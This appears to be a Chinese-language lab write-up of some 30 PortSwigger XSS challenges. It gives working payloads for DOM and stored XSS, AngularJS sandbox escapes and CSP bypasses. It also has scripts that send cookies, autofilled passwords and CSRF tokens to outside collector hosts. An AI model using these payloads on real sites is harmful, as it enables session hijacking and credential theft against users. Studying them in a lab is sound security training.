---
title: PortSwigger XSS 靶场
categories:
  - 2026极客
  - Web
tags:
  - XSS
  - 靶场
description: web 靶场
abbrlink: 4f09ab4f
date: 2026-12-27 20:24:00
---

<!-- more -->

## 1. 反射型无过滤

- 反射型，无过滤

## 2. 存储型无过滤

- 存储型，无过滤

## 3. document.write 拼接

- 前端查询源码：

```html
<script>
    function trackSearch(query) {
        document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
    }
    var query = (new URLSearchParams(window.location.search)).get('search');
    if(query) {
        trackSearch(query);
    }
</script>
```

- DOM 型无过滤；搜索和评论都被实体编码后展示，服务端模板回显处打不通
- 做查询动作时代码块直接取 URL 后的参数进行拼接，存在 XSS：提前闭合 `document.write` 中的 `img` 标签，让 `script` 标签逃逸出来即可
- 输入在 JS 运行时被提取，再进行拼接
- 真正的查询由后端完成，这个函数只做记录跟踪
- F12 的“元素”面板可以直接看到解析后的 DOM，对前端分析降噪效果很好

## 4. innerHTML 与事件属性

- 输出方法变成 `innerHTML`，不能直接写 `script`，也没有标签可供逃逸
- 选择事件属性，输入 `<img src=null onerror=alert(1)>` 即可

## 5. 超链接伪协议

- 超链接注入：feedback 页面有个方法无过滤提取 `returnPath` 参数作为超链接，初始值设为 `/` 即根目录，本意是点击 back 能跳转回主页，但没有限制输入
- `.attr()` 不解析 HTML，会把输入当作原始文本处理，所以闭合逃逸失效
- 采用 JavaScript 伪协议，在超链接中执行命令：`javascript:alert(1)`

## 6. jQuery 选择器与 hashchange

- 前端监听 `hashchange` 的源码：

```html
<script>
    $(window).on('hashchange', function(){
        var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
        if (post) post.get(0).scrollIntoView();
    });
</script>
```

- jQuery 选择器注入
- 调用浏览器窗口对象监听 `hashchange` 事件（`#` 后面部分发生变化），将 `#` 后内容 URL 解码后放入 jQuery 选择器，再寻找 class 为 `blog-list` 的 section，在 `h2` 标题中筛选文字包含该变量的内容，然后滚动到页面相关位置
- 低版本 jQuery 传入的字符串包含 HTML 标签时，会将其作为 HTML 解析并创建 DOM 元素，而不是纯选择器文本
- 尝试直接在 `#` 后输入 `script` 弹窗，不触发；猜测是与 `innerHTML` 相似的解析规则导致；改为 `img` 事件属性，成功触发，但没有通关
- 这关的通关条件是通过漏洞点让模拟受害者的浏览器弹窗，也就是需要自动变更 `#` 后面的内容
- 逻辑绑定在 `hashchange` 上，直接在 `#` 后拼接 payload，hash 不会变化，无法触发；因此先用 `<iframe>` 预加载网站，加载完成后在 `onload` 中修改 `src` 追加 payload：
- payload：

```html
<iframe src="https://0aab005704cc84b7830a19ce0006007b.web-security-academy.net/#" onload="this.src += '<img src=x onerror=alert(1)>'"></iframe>
```

- 将 payload 放进攻击服务器，deliver exploit to victim 即可

## 7. 属性闭合逃逸

- 查看前端源码，由 `<input type=text placeholder='Search the blog...' name=search value="&lt;script&gt;alert(1)&lt;/script&gt;">` 得知尖括号被编码，无法通过创建标签执行代码
- 只能提前闭合逃逸出来，借用已有标签增加新的事件属性
- payload：`" onmouseover="alert(1)`
- 尝试 `onclick` 能触发，但不显示 solve

## 8. 评论超链接伪协议

- 提示双引号被编码，即无法闭合逃逸
- 尝试后发现评论中的网址会被插入超链接标签中，且内容可控，使用 JavaScript 伪协议

## 9. 单引号逃逸与表达式求值

- 前端对输入网址做了限制：`<input pattern="(http:|https:).+" type="text" name="website">`，但前端的防护措施都是无效的，BP 抓包改包即可，同样使用 JavaScript 伪协议
- 另一种办法是直接 F12 删除本地 DOM 里的限制
- 两种办法全部失败，返回 `invalid website`，说明后端可能也做了过滤，注入点不在这里
- 重新看前端源码：先用单引号包裹输入，再用 `document.write` 把编码后的输入拼接到追踪统计中；目标是在变量获取的时候就触发弹窗，但后端编码尖括号，无法创建新标签
- 输入 `'-alert(1)-'`：两端引号闭合左右引号，中间用减号使解析器进入计算状态，先尝试将 `alert(1)` 计算求值，由此执行 `alert(1)`
- 减号在这里起到连接两个字符串、防止语法错误的作用，让表达式为 `空串 减 alert(1) 减 空串`，而不是两个字符串直接挨着导致报错
- `';alert(1)//` 也能通过，即闭合整句话插入新命令，借用上下文里的 `script` 标签

## 10. 闭合 select 标签

- 由查询库存页面的源码获得：

```html
var stores = ["London","Paris","Milan"];
var store = (new URLSearchParams(window.location.search)).get('storeId');
document.write('<select name="storeId">');
if(store) {
    document.write('<option selected>'+store+'</option>');
}
for(var i=0;i<stores.length;i++) {
    if(stores[i] === store) {
        continue;
    }
    document.write('<option>'+stores[i]+'</option>');
}
document.write('</select>');
```

- 逻辑是从 URL 参数 `storeId` 获取值，然后用 `document.write` 拼接进下拉选项中，无过滤，存在注入点
- 先闭合 `select` 标签，再写一个事件属性即可
- payload：`&storeId=</select><img src=null onerror=alert(1) >`

## 11. AngularJS 插值沙箱

- AngularJS 是前端 JS 框架，`ng-app` 是它的启动标记；若 HTML 节点带有 `ng-app`，它便会接管此区块，将其中的内容做模板处理
- `{{表达式}}` 是它的插值语法，会自动计算其中的表达式并执行
- AngularJS 有自己的表达式沙箱/作用域，`alert` 这类全局函数通常不在作用域里，直接写可能报错找不到 `alert`，因此要通过 JS 对象链获取 `Function` 去执行 `alert`
- 常见 payload：
  - `{{constructor.constructor('alert(1)')()}}`
  - `{{$on.constructor('alert(1)')()}}`
- **原理**
  - `constructor` 是对象的构造函数
  - `constructor.constructor` 能拿到 `Function`
  - `Function('alert(1)')()` 动态创建并执行函数，就调用了全局 `alert(1)`
- 前端源码可以看到主体标签中含有 `ng-app`，所以直接在输入框注入即可

## 12. eval 与反斜杠逃逸

- 反射型 DOM，输入被处理为 `search-results` 回显；在源代码中获取 `searchResults.js` 文件，找到 source 与 sink 点
- `xhr.onreadystatechange = function()` 是等待异步请求状态变化时回调，请求完成且状态码为 200 时，拿返回结果用 `eval` 执行：

```js
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();
```

- 目标明确为获取后端返回的响应体结构，再根据结构构造闭合逃逸，将执行语句注入
- 在 F12 的网络中找到 `search-results?search=xx` 的响应内容为 `{"results":[],"searchTerm":"xx"}`，由此得知输入内容被嵌入的位置
- 通过改变输入字符测绘转义黑名单，发现转义符 `\` 本身没有被转义，可以通过输入转义符进行逃逸

## 13. escapeHTML 单次替换

- 存储型 DOM；评论页面前端向后端请求数据后调用 `JSON.parse(this.responseText)`，把 JSON 转成 JS 数组（`JSON.parse` 不同于 `eval`，只按 JSON 语法解析数据，不将内容当作代码执行）：

```js
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();
    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }
```

- 漏洞点在 escape 函数上：对尖括号使用 `replace` 方法进行转义替换，但只对第一次生效
- 测试发现后端似乎还对 `/` 进行了实体编码，因此使用 `img` 事件属性
- 在语句前加入一对尖括号，使得替换函数失效
- payload：`<><img src=null onerror=alert(1)>`

## 14. 属性爆破与 onresize

- 提示禁止几乎所有标签、属性、方法，使用 BP 进行爆破，返回 200 的为 `body` 标签
- 将 payload 改为 `<body $$=x>` 再次爆破可用属性，返回 200 的数量较多：

![爆破可用属性](01-level14-bruteforce.png)

- 选择满足题意（加载时能够自动触发）的事件属性 `onresize`（页面大小发生变化时触发）
- 使用 `iframe` 进行内嵌窗口预加载，`onload` 事件自动改变页面大小，然后 `onresize` 执行命令：

```html
<iframe src="https://0acb0051042f55ca89eacda6007a0068.web-security-academy.net/?search=%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

- 解码后即为 `网址?search=<body onresize=print()>` 加 `onload=this.style.width='100px'`，先预加载一个“会在页面大小发生变化后触发命令”的网址，再添加“预加载完成后改变页面大小”的事件属性

## 15. 自定义标签与 onfocus

- 提示禁止除自定义标签外的所有标签
- 如果不是标准标签，HTML5 解析的时候会创建类型为 `HTMLUnknownElement` 的元素，正常放进 DOM 树中，此标签具有正常标签的功能（全局属性、全局事件等）
- 创建一个 `xss` 标签，使用全局事件触发命令执行，选择 `onfocus`，有三种触发方法：
  - 先使用 `tabindex="1"` 让未知标签进入 Tab 顺序，变为可聚焦元素
  - `autofocus` 属性，页面加载自动聚焦：`<xss tabindex="1" autofocus onfocus="alert(document.cookie)">`
  - URL 锚点 `#x`：设置 `id="x"`，锚点会在浏览器加载后自动滚动并聚焦到 `id="x"` 的元素：`<xss id="x" tabindex="1" onfocus="alert(document.cookie)">`
- 写一个简单的网页，用 `script` 标签包裹 `location` 重定向
- `autofocus` payload 实测成功：

```html
<script>location = 'https://0a23008403d426e180ab44e4006500ea.web-security-academy.net/?search=%3Cxss+tabindex%3D1+autofocus+onfocus%3Dalert%28document.cookie%29%3E';</script>
```

- `#x` 失败，排错后得知 `#` 不能编码，否则会被当作查询参数的一部分；更改后成功：

```html
<script>location = 'https://0ad500c603b5b5c1819549ee00be006b.web-security-academy.net/?search=%3Cxss%20id%3D%22x%22%20tabindex%3D%221%22%20onfocus%3D%22alert(document.cookie)%22%3E#x';</script>
```

## 16. SVG 动画 onbegin

- BP 爆破出所有能使用的标签：`animatetransform`、`image`、`svg`、`title`
- 采用 `svg` + `animatetransform` 继续爆破出可用事件 `onbegin`
- `svg` 常见的 `onload` 与 `script` 标签解析实体编码两种用法在这里都被禁，因此选择 `svg` + `animatetransform`
- **原理**
  - `svg` 与 `animatetransform` 存在语法依赖：`svg` 标签会让浏览器进入 SVG 解析环境
  - 只有在该环境中，`animatetransform` 才会被浏览器当成 SVG 动画元素
  - 当动画开始播放时，自动触发 `onbegin` 事件
- payload：`<svg><animatetransform onbegin=alert(1)>`

## 17. canonical 链接与 accesskey

- 输入被反射到页面的规范链接（canonical link）标签中，尖括号被转义，无法注入新标签；引号没被转义，因此提前闭合属性，通过追加新属性实施 XSS 攻击
- 增加 `accesskey='x' onclick='alert(1)'`
- **原理**
  - `accesskey` 是给 link 元素设置快捷键为 `x`，它是 HTML 全局属性，作用是把某个按键绑定到元素上
  - 在 Chrome 里按下对应的 accesskey 组合键会激活/点击这个元素，进而触发它的 `onclick`
  - 这样就弥补了 link 元素不回显在页面上、无法点击的缺陷
- payload：`%27accesskey%3D%27x%27onclick%3D%27alert(1)`

## 18. 闭合 script 标签

- 单引号和转义符被转义，无法通过转义转义符再闭合单引号逃逸
- 输入常规 XSS 后进入前端查看源码，发现在 `document.write` 处的输入被编码了，那个位置不存在闭合逃逸的可能，同时此处模板固定，能够改变的只有参数值：

```js
var searchTerms = '<script>alert(1)</script>';
document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
```

- 但前面定义并获取变量值的时候没有做过滤（输入被提取出来直接放进源码），可以用 `script` 结束标签提前闭合，让后面的部分逃逸出来
- payload：`</script><script>alert(1)</script>`

## 19. 反斜杠转义逃逸

- 尖括号、双引号被编码，单引号被转义，但没有转义转义符 `\`
- 直接转义转义符并闭合单引号逃逸，分号结束语句，在 `script` 标签内执行 `alert`
- `//` 双斜杠注释掉后面的语句，防止报错
- payload：`\';alert(1)//`

## 20. 事件属性实体编码

- 存储型：尖括号、双引号被编码，单引号、转义符被转义，没有逃逸空间
- 发普通评论后发现网址会被插入为超链接元素，并且有 `onclick` 触发
- 事件属性值中的实体编码会先被解析器解码还原再执行，所以拦截是无效的
- payload：`http://www.q.com&apos;);alert(1)//`（能够弹窗，但由于题目判定问题，无法显示已完成）

## 21. 模板字符串插值

- 单双引号、尖括号、反斜杠、反引号均被编码
- 输入被放进反引号中，属于模板字符串，具有可以在字符串内部用 `${表达式}` 直接嵌入并执行 JS 表达式的特殊功能
- payload：`${alert(1)}`

## 22. 外带 cookie 登录

- 利用存储型 XSS 窃取 bot 的 cookie 并登录，限制只能出网到 BP 内置 Collaborator
- 获取数据的时候记得编码一下，防止特殊字符把请求截断
- payload：

```html
<script>new Image().src="https://1pr60xazfuegfa2qg5b3lv9gy74ysqgf.oastify.com/?c="+encodeURIComponent(document.cookie);</script>
```

- 成功取得 cookie，URL 编码后的形式解码为 `secret=xwPajjJBw6iwBQ2jnhu0Gba5z5HnDe24; session=pQ54E2pWbneiCvDx4le9NiNJi2Fulacl`
- 拿着解码后的 `session` 登录，即可通关

## 23. 自动填充账密窃取

- 目标改为获取账号密码：在评论中注入两个输入框，分别为 `username` 与 `password`
- 利用密码管理器的自动填充功能触发 `onchange` 事件，用 `new Image().src` 把输入框中的值拼接到 URL 出网即可
- payload：

```html
<input name=username id=username><input type=password name=password onchange="if(this.value.length) new Image().src='http://1pr60xazfuegfa2qg5b3lv9gy74ysrgg.oastify.com/?u='+encodeURIComponent(username.value)+'&p='+encodeURIComponent(this.value)">
```

- 使用 `if` 判断，当当前输入框内值的长度大于 0 即为真时才触发，将两个值分别作为两个变量发送
- 在发送至 Collaborator 的请求包中得到账户名为 `administrator`，密码为 `ainh6n05shmdxi13u04y`：

![Collaborator 收到账号密码](02-level23-collaborator.png)

- 用该账号密码登录，通关

## 24. 同源读取 csrf token

- 存储型 XSS 绕过 CSRF 防御修改邮箱
- XSS 在 bot 当前页面上下文中执行，具备直接读取页面中 csrf token 的能力，进而带着此 token 通过 POST 方法发起请求，使 CSRF 防御失效
- `new Image` 只能发起 GET，因此此处失效
- 评论中输入即可：先设置 `onload` 异步回调发 POST 请求，再从 my-account 界面获取 token

```html
<script>
  var req = new XMLHttpRequest();
  req.onload = function() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('POST', '/my-account/change-email', true);
    changeReq.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    changeReq.send('csrf=' + token + '&email=test@test.com');
  };
  req.open('GET', '/my-account', true);
  req.send();
</script>
```

## 25. AngularJS 无引号沙箱逃逸

- 漏洞成因（客户端模板注入 CSTI）：服务器遍历所有 GET 参数，把参数名直接拼进控制器代码 `$parse(key)`，而 `$parse` 会把这个字符串当 Angular 表达式编译执行
- 参数值里的引号会被实体编码（`'` → `&apos;`、`"` → `&quot;`），所以表达式里写不了字符串字面量，题目还禁用了 `$eval`：

```js
angular.module('labApp', []).controller('vulnCtrl', function($scope, $parse) {
    $scope.query = {};
    var key = 'search';
    $scope.query[key] = '1';
    $scope.value = $parse(key)($scope.query);
    var key = 'toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(...)';
    $scope.query[key] = '1';
    $scope.value = $parse(key)($scope.query);   // ← 表达式在这里进 $parse
});
```

- URL 里哪些符号要编码、哪些必须裸写：
  - `&` 必须裸写：用来切出第二个参数，让整段表达式变成参数名；写成 `%26` 时它只是 `search` 值里的普通字符，既让 `search` 值达到 165 字符撞上 ≤120 的长度限制，又让 payload 掉回参数值里，永远不会进 `$parse`
  - `%3d`（`=`）必须编码：服务器按原始 `=` 拆参数名/值，编码后 `charat=[].join;...` 中的 `=` 不会提前截断参数名，等参数名 URL 解码时才还原进 `var key`
  - 末尾裸 `=1` 只是 URL 层的参数分隔符，给出第二个参数的值 `1`（页面显示 `1 search results`），它不进入 `$parse` 表达式
- 无引号造出 `String`：`$scope.query` 从原型链继承了 `toString()`，调用它免费得到一个字符串，再 `.constructor` 拿到 `String`（`ensureSafeObject` 只拦 `b.constructor === b` 的自引用 Function、`window`、DOM 节点等，不拦 `String`），于是 `String.fromCharCode(数字...)` 可以把 ASCII 码拼成任意字符串
- `toString().constructor.prototype.charAt=[].join` 打瞎的是词法分析器，不是“检查 constructor/alert 敏感词的 charAt”：
  - Angular 1.4.4 的 `lex()` 用 `this.text.charAt(this.index)` 取单个字符，再交给 `isIdent()` 判断 `"a" <= ch && ch <= "z" || "A" <= ch && ch <= "Z" || "_" === ch || "$" === ch`
  - 替换 `String.prototype.charAt` 为 `[].join` 后，`s.charAt(i)` 实际执行 `[].join.call(s, i)`，返回 `"x2=2a2l2e2r2t2(212)"` 这类长串；按 JS 字符串比较 `"a" <= "x2=2a2..." <= "z"` 恒为真，于是 `}`、`;`、`(`、`/` 全被当成合法标识符字符，语法检查失效
  - 沙箱本身没有按名字黑名单 `alert`；它靠 `ensureSafeMemberName`（拦 `__proto__` 等危险属性名）、`ensureSafeObject`（拦 `window`/Function 自引用）、`ensureSafeFunction`（拦 `call`/`apply`/`bind`）检查
- `orderBy` 做二次编译入口：`[1]|orderBy:toString().constructor.fromCharCode(数字...)=1`
  - `|` 是 Angular 过滤器语法（不是 JS 按位或），`[1]` 提供必需的数组，冒号后是传给过滤器的谓词参数
  - `orderBy` 内部会把冒号后的谓词字符串再次交给 `$parse` 编译求值，相当于沙箱里现成的二次 eval；它之所以能执行 JS 是因为这个二次编译，而不是“排序”本身
  - 污染语句必须在利用语句之前，用 `;` 串在同一条表达式里：第一段先完成 `charAt` 全局污染，等 `orderBy` 第二次编译谓词时词法器已失效，顺序不能反
- payload：

```text
https://<你的靶场ID>.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,49,125,32,125,32,125,59,97,108,101,114,116,40,49,41,47,47)=1
```

- 数字串解码为 `x=1} } };alert(1)//`，花括号不在前端源码里，是 `$parse` 编译 `orderBy` 谓词时拼出来的 `new Function` 代码体，注入点被三层花括号包着，所以三个 `}` 一层层闭掉，`alert(1)` 才落到顶层 window 执行，`//` 注释掉后面残余代码：

  ```js
  "use strict";
  var fn = function(s, l, a, i) {
    var v5, v6 = l && ('...' in l);
    if (!(v6)) {
      if (s) { v5 = s.x=1 } } };alert(1)//;}}
    else { v5 = l.x=1 } } };alert(1)//;}
    return v5;
  };
  ```

  - 三个 `}` 依次对应 `if(s){`、`if(!(v6)){`、`var fn=function(...){`
  - 不能直接在花括号里写 `alert`，因为 `s` 是 `$scope` 不是 window，Angular 会把 `alert` 编译成 `s.alert`，找不到就是 undefined 调用直接跳过；外面还包着 `ensureSafeFunction` 和 `ensureSafeObject`，所以必须跳出去
  - 黑盒怎么知道有几层花括号：故意让 `new Function` 报语法错，Chrome Console 的 `SyntaxError` 会把出错那一整行生成代码直接打出来，括号结构自己就露出来了；探针就是把 `fromCharCode` 只生成 `x=1}`（`120,61,49,125`）：

```text
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,49,125)=1
```

## 26. CSP 下的 AngularJS 绕过

- 双重限制：CSP（`script-src 'self'` 一类，禁止内联 `<script>` 与 `on*` 原生事件属性，但允许同源脚本）+ AngularJS 沙箱
- Angular 检测到 CSP 后进入 CSP 模式，会换一套表达式解析方式、避免使用 `Function` 构造函数，因此第 25 关那套 `charAt` 污染 + `orderBy` 二次编译在这里失效
- payload（放进 exploit server 的 Body，Store 后 Deliver，域名换成当次实例）：

```html
<script>
location='https://<你的靶场ID>.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x';
</script>
```

- 逐段拆解：
  - `ng-focus` 是 Angular 自己的指令属性，不是浏览器原生 `onfocus`，表达式由 Angular 内部解析执行，不走内联脚本 → 绕过 CSP
  - `$event` 是 Angular 在事件指令中注入的事件对象；`$event.composedPath()`（Chrome 新版，旧版为 `$event.path`）返回事件传播路径数组 `[input, ..., body, html, document, window]`，最后一项是 `window`；作用是把 window 藏进数组，不显式写 `window`
  - `|orderBy:'...'`：`|` 是 Angular 过滤器语法，`orderBy` 会遍历左边数组、把冒号后的谓词表达式对每一项求值；遍历到 `window` 时谓词就在 window 作用域下执行；这关允许使用字符串，和第 25 关“无字符串”不同
  - 谓词写 `(z=alert)(document.cookie)` 而非直接 `alert(document.cookie)`：先把全局 `alert` 赋给变量 `z`，再通过 `z(...)` 间接调用，不触发 Angular 沙箱对 `window` 直接调用的检查
  - `#x` 是 URL 锚点，浏览器加载后自动聚焦 `id=x` 的元素触发 `ng-focus`；`#` 必须裸写不能编码成 `%23`，否则会被当成查询参数的一部分，所以要借 exploit server 跳转过去

## 27. SVG animate 改 href

- 事件属性和超链接被禁，`svg` 的 `animate` 标签可用，因此可以用 `animate` 动态修改属性值
- payload：

  ```html
  <svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>
  ```

  - `attributeName=href` 要动态修改父级 `<a>` 标签的 `href` 属性：a 标签中并没有直接出现 `href` 属性，WAF 放行，而页面加载后由 `animate` 动态设置
  - 使用 JavaScript 伪协议
  - 按要求制作 click 图标

## 28. fetch 追加实参

- 前端把输入拼接进超链接中进行访问记录，并设置返回根目录的跳转动作：`<a href="javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d4'}).finally(_ => window.location = '/')">Back to Blog</a>`
- 初始思路是闭合逃逸，但特殊字符被拦截（圆括号、空格、方括号、尖括号、双引号）
- payload：`'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'`
- 被拼接后即塞入第二个表达式参数，使 `fetch` 函数执行前先计算表达式：

```js
fetch('/analytics',
  {method:'post', body:'/post?postId=5'},
  x = x => { throw/**/onerror=alert, 1337 },
  toString = x,
  window + '',
  {x: ''}
).finally(...)
```

- 无法直接写 `alert()`：可以通过反引号模板调用，也可以通过 `throw` + `onerror` 调用
- 内联注释绕过空格
- 定义代码块并命名为 `x`，方便后续调用
- 将 `window.toString` 属性改为 `x`
- `window+''` 将 window 对象和空字符串相加，JS 中对象加字符串会进行类型转换，触发 `window.toString`
- 相当于执行 `x()`，绕过了圆括号拦截，成功调用函数

## 29. 表单注入与外带 token

- 使用题目所给账号登录，进入更新邮箱页面，查看页面源码，发现表单中有隐藏字段：

```html
<input required type="hidden" name="csrf" value="C38vv4JI5ejloMmpzTHjJgbRtpJOeQ8G">
```

- 即输入中带有 csrf token，且使用 POST 方法发往 `/my-account/change-email`，因此目标是取得 bot 的 csrf token
- 观察实时 DOM 渲染，发现 `label` 标签下的 `name="email"` 标签是没有自动完成属性的元素，也就是存在隐藏参数值没有被完整补全：

![email 输入框初始 DOM](03-level29-email-input.png)

- 此时 `value` 是空的；尝试在 URL 参数中添加 `email=任意邮箱值`，发现在输入框中出现注入的语句，右侧 DOM 中也显示出输入语句被直接拼接至 `value` 中，因此只需要引号闭合逃逸：

![email 参数拼进 value](04-level29-email-reflect.png)

- CSP 中没有限制 `form-action` 与 `navigate-to`，因此表单的提交路径是不受限的
- 逃逸出来后添加 `button` 标签：通过 `formaction="https://exploit-.../exploit"` 覆盖表单原本的 `action`，将提交目标改为攻击服务器；`formmethod="get"` 覆盖表单原本的 POST 改成 GET；bot 点击此按钮就会把所有带有 `name` 的字段（`email` 和 `csrf`）发送至攻击服务器
- 脚本如下，解码后为 `/my-account?email=foo@bar"><button formaction="https://exploit-.../exploit" formmethod="get">Click me</button>`：

```html
<script>
location = 'https://0ae000530457c7c381db94940093008e.web-security-academy.net/my-account?email=foo%40bar%22%3E%3Cbutton+formaction%3D%22https%3A%2F%2Fexploit-0a1d0098041fc75a813193a3011c00e8.exploit-server.net%2Fexploit%22+formmethod%3D%22get%22%3EClick+me%3C%2Fbutton%3E';
</script>
```

- 发送后在记录中的 GOT 后可以得到 token 值 `eBbqPmD2Z9gBHVeJ0uUx5tQvmBHt1oOY`
- 后来发现获取 token 并没有什么用：修改邮箱还需要 bot 的 session，而我们无法通过页面信息外带 session，也就是有更改所需的 token 值，但无法登录 bot 的账号
- bot 的设置是看到 click 就会点，因此如果只是为了达到更改 bot 邮箱的目的，根本不需要窃取 token，而是直接用 bot 的浏览器（存储着 session 和 csrf token 的客户端）发起请求即可
- 脚本如下，解码后为 `/my-account?email=hacker@evil-user.net"><button type="submit">Click me</button>`：

```html
<script>
location = 'https://0ae000530457c7c381db94940093008e.web-security-academy.net/my-account?email=hacker%40evil-user.net%22%3E%3Cbutton+type%3D%22submit%22%3EClick+me%3C%2Fbutton%3E';
</script>
```

- 此外，题目所给的悬空标记被 CSP 策略拦截：悬空标记的本意是开一个不闭合引号的属性，浏览器会往后找直至下一个引号，把中间所有 HTML 都当作属性值吞进去，直到遇见引号，将 csrf token 包含在其中，就能将其外带
- 使用 `base target` 为页面所有链接设置 `window.name`（标签页窗口自带的字符串属性，可读可写，能够跨域读取信息），因此使用悬空标记 `target='` 将 csrf token 包括进 `window.name` 中
- 让浏览器在跳转到攻击服务器时将窗口名设置为带有 token 的部分，窗口加载攻击服务器页面
- 随后让攻击服务器读取当前窗口名 `window.name` 作为参数访问本机，便能在日志中得到 token
- 脚本如下：`if` 走两次分支，窗口名为空则去包含 token，点 Click me 后跳转回攻击服务器进行二次判定，此时窗口名不为空，读取并发送：

```html
<script>
if (window.name) {
  new Image().src = '/exploit?DATA=' + encodeURIComponent(window.name);
} else {
  location = 'https://0ae000530457c7c381db94940093008e.web-security-academy.net/my-account?email="><a href="https://exploit-0a1d0098041fc75a813193a3011c00e8.exploit-server.net/exploit">Click me</a><base target=\'';
}
</script>
```

## 30. CSP 注入 script-src-elem

- 后端返回的响应头中，直接将可控的 `token` 值拼接进了 CSP，因此可以通过 CSP 注入覆盖原规则，对内联脚本放行，实现 XSS 攻击
- `script-src`：控制页面所有脚本来源（包括 `<script>` 标签和事件处理器）
- `script-src-elem`：Chrome 75+ 引入的更细粒度指令，专门控制 `<script>` 标签；浏览器规定 `script-src-elem` 的优先级高于 `script-src`，会覆盖后者对 `<script>` 元素的限制
- `'unsafe-inline'`：允许执行内联脚本
- payload：`https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cscript%3Ealert%281%29%3C%2Fscript%3E&token=;script-src-elem%20%27unsafe-inline%27`
- 即两个动作：`token` 注入改变 CSP 策略，直接进行最基础的 XSS 攻击
